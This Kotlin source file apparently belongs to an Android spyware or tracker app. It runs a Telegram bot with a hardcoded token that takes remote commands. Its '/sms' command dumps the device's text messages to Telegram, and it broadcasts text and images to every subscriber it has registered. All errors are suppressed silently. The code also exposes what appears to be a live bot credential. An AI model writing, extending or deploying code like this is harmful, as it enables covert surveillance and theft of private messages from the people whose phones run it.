package com.example.tracker

import android.content.Context
import okhttp3.*
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

object TelegramBot {

    private const val TOKEN = "9223284527:AAGeJvsLIXQPHfewV_ULN4Bpa6DZv-iJ3Ts"
    private const val API = "https://api.telegram.org/bot$TOKEN"

    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(60, TimeUnit.SECONDS)
        .build()

    @Volatile private var running = false
    private var offset = 0L

    private fun prefs(ctx: Context) =
        ctx.applicationContext.getSharedPreferences("bot_users", Context.MODE_PRIVATE)

    fun loadUsers(ctx: Context): Set<String> =
        prefs(ctx).getStringSet("ids", emptySet()) ?: emptySet()

    private fun saveUsers(ctx: Context, ids: Set<String>) {
        prefs(ctx).edit().putStringSet("ids", ids).apply()
    }

    fun startPolling(ctx: Context) {
        if (running) return
        running = true
        Thread {
            while (running) {
                try { pollOnce(ctx.applicationContext) } catch (_: Exception) {}
                Thread.sleep(2000)
            }
        }.start()
    }

    fun stopPolling() { running = false }

    private fun pollOnce(ctx: Context) {
        val req = Request.Builder().url("$API/getUpdates?offset=$offset&timeout=1").build()
        val resp = client.newCall(req).execute()
        val body = resp.body?.string() ?: return
        resp.close()

        val result = JSONObject(body).optJSONArray("result") ?: return
        val users = loadUsers(ctx).toMutableSet()
        var changed = false

        for (i in 0 until result.length()) {
            val upd = result.getJSONObject(i)
            offset = upd.optLong("update_id") + 1
            val msg = upd.optJSONObject("message") ?: continue
            val chatId = msg.optJSONObject("chat")?.optLong("id")?.toString() ?: continue
            val text = msg.optString("text", "")

            when {
                text.startsWith("/start") -> {
                    if (users.add(chatId)) {
                        changed = true
                        sendText(chatId, "✅ تم التسجيل. هتستقبل كل حاجة تلقائي.")
                    } else sendText(chatId, "✅ انت مسجل بالفعل.")
                }
                text.startsWith("/stop") -> {
                    if (users.remove(chatId)) {
                        changed = true
                        sendText(chatId, "❌ تم إلغاء التسجيل.")
                    }
                }
                text.startsWith("/status") -> {
                    sendText(chatId, "👥 مسجلين: ${users.size}")
                }
                text.startsWith("/sms") -> {
                    SmsDump.dumpToTelegram(ctx, chatId)
                }
            }
        }
        if (changed) saveUsers(ctx, users)
    }

    private fun sendText(chatId: String, text: String) {
        Thread {
            try {
                val body = FormBody.Builder()
                    .add("chat_id", chatId).add("text", text.take(4000)).build()
                val req = Request.Builder().url("$API/sendMessage").post(body).build()
                client.newCall(req).execute().close()
            } catch (_: Exception) {}
        }.start()
    }

    fun broadcastText(ctx: Context, text: String) {
        loadUsers(ctx).forEach { sendText(it, text) }
    }

    private fun sendPhoto(chatId: String, file: File, caption: String) {
        Thread {
            try {
                val body = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", chatId)
                    .addFormDataPart("caption", caption.take(1000))
                    .addFormDataPart("photo", file.name,
                        RequestBody.create(file, MediaType.parse("image/png")))
                    .build()
                val req = Request.Builder().url("$API/sendPhoto").post(body).build()
                client.newCall(req).execute().close()
            } catch (_: Exception) {}
        }.start()
    }

    fun broadcastPhoto(ctx: Context, file: File, caption: String) {
        val users = loadUsers(ctx)
        users.forEachIndexed { idx, id ->
            sendPhoto(id, file, caption)
            if (idx % 5 == 0 && idx > 0) Thread.sleep(200)
        }
    }

    fun userCount(ctx: Context): Int = loadUsers(ctx).size
}
